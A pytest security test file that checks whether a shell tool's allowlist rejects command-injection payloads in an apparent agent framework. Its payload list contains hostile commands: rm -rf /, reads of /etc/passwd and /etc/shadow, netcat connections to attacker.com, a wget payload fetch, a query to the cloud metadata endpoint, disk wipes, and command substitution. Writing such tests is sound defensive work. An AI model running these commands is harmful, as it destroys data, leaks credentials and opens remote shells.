"""Security tests for shell command allowlist and injection prevention."""

import pytest

from app.models.tool import EvidenceKind, ToolInput
from app.tools.shell import ShellTool, validate_command


def test_command_injection_attacks_rejected():
    attack_payloads = [
        "pytest; rm -rf /",
        "pytest ; cat /etc/passwd",
        "pytest && curl https://malicious.site",
        "pytest || nc -lvp 4444",
        "pytest | nc attacker.com 80",
        "pytest `whoami`",
        "pytest $(id)",
        "python -m pytest > /etc/crontab",
        "python -m pytest < /etc/shadow",
        "pytest ../../secret.py",
        "eval('pytest')",
        "exec('pytest')",
        "sudo pytest",
        "su - root -c pytest",
        "chmod +x script.sh",
        "chown root:root /bin/sh",
        "dd if=/dev/zero of=/dev/sda",
        "mkfs.ext4 /dev/sda1",
        "curl http://169.254.169.254/latest/meta-data/",
        "wget http://malicious.site/payload.sh",
    ]

    for attack in attack_payloads:
        allowed, reason = validate_command(attack)
        assert allowed is False, f"Attack was incorrectly allowed: '{attack}'"


@pytest.mark.asyncio
async def test_shell_tool_rejects_injection_with_security_evidence():
    tool = ShellTool()
    inp = ToolInput(
        arguments={"command": "pytest; cat /etc/passwd"},
        requesting_agent="tester",
        mission_id="sec-shell-mission",
    )
    result = await tool.execute(inp)
    assert result.success is False
    assert result.evidence.kind == EvidenceKind.PERMISSION_DENIED
    assert "Command rejected" in result.error
